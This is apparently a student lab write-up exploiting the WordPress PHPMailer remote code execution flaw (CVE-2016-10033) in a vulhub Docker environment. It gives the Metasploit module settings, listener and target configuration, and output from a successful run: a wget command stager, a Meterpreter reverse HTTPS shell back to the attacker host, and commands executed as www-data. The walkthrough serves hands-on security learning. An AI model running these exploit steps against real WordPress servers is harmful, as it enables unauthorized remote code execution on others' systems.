I have chosen WWordPress Core - Image Remote Code Execution

CVE code is CVE-2016-10033

In folder /vulhub/wordpress/pwnscriptum i launched the app

scr: 1

I needed third optin, so I executed command:

```
use 3
```

Options of exploit:

```
Module options (exploit/unix/webapp/wp_phpmailer_host_header):

   Name       Current Setting  Required  Description
   ----       ---------------  --------  -----------
   Proxies                     no        A proxy chain of format type:host:port[,type:host:port][...]
   RHOSTS                      yes       The target host(s), see https://docs.metasploit.com/docs/using-metasp
                                         loit/basics/using-metasploit.html
   RPORT      80               yes       The target port (TCP)
   SSL        false            no        Negotiate SSL/TLS for outgoing connections
   SSLCert                     no        Path to a custom SSL certificate (default is randomly generated)
   TARGETURI  /                yes       The base path to the wordpress application
   USERNAME   admin            yes       WordPress username


   When CMDSTAGER::FLAVOR is one of auto,tftp,wget,curl,fetch,lwprequest,psh_invokewebrequest,ftp_http:

   Name     Current Setting  Required  Description
   ----     ---------------  --------  -----------
   SRVHOST  0.0.0.0          yes       The local host or network interface to listen on. This must be an addre
                                       ss on the local machine or 0.0.0.0 to listen on all addresses.
   SRVPORT  8080             yes       The local port to listen on.


Payload options (linux/x64/meterpreter_reverse_https):

   Name   Current Setting  Required  Description
   ----   ---------------  --------  -----------
   LHOST                   yes       The local listener hostname
   LPORT  8443             yes       The local listener port
   LURI                    no        The HTTP Path


Exploit target:

   Id  Name
   --  ----
   0   WordPress 4.6 / Exim
```

Executed:
```
docker network connect pwnscriptum_default metasploit
```

To connect metasploit and wordpress to one network

Configured LHOST and LPORT:
```
set LHOST 172.20.0.4
set LPORT 4444
```

With command:

```
sudo docker inspect 3a397a1d5391 | grep IPAddress
```

Discoveres IP of wordpress: 172.20.0.3

And configured RHOSTS:

```
set RHOSTS 172.20.0.3
set RPORT 80
```

Exploit worked

```
[*] Started HTTPS reverse handler on https://172.20.0.4:4444
[*] Generating wget command stager
[*] Using URL: http://172.20.0.4:8585/ormacoxa
[*] Generating and sending Exim prestager
[*] Sending stage (39923 bytes) to 172.20.0.3
[*] Command stager progress: 100.00% (667/667 bytes)
[*] Meterpreter session 1 opened (172.20.0.4:4444 -> 172.20.0.3:53248) at 2026-06-15 14:35:10 +0200
```

And when I opened shell session I could exxecute commands:

```
whoami
www-data

id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

uname -a
Linux pwnscriptum-web-1 4.15.0-generic #100-Ubuntu SMP x86_64 GNU/Linux
```



